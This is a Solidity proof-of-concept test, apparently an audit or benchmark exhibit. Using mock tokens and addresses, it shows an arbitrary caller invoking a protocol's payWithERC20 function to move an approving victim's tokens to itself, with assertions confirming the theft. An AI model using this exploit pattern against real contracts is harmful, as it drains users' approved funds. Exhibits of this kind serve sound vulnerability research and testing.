// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal setup: victim holds tokens and approves the protocol as spender
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attack: arbitrary caller invokes payWithERC20 redirecting victim funds to self
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 1000e18, "victim funds not stolen");
        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not gain");
    }
}
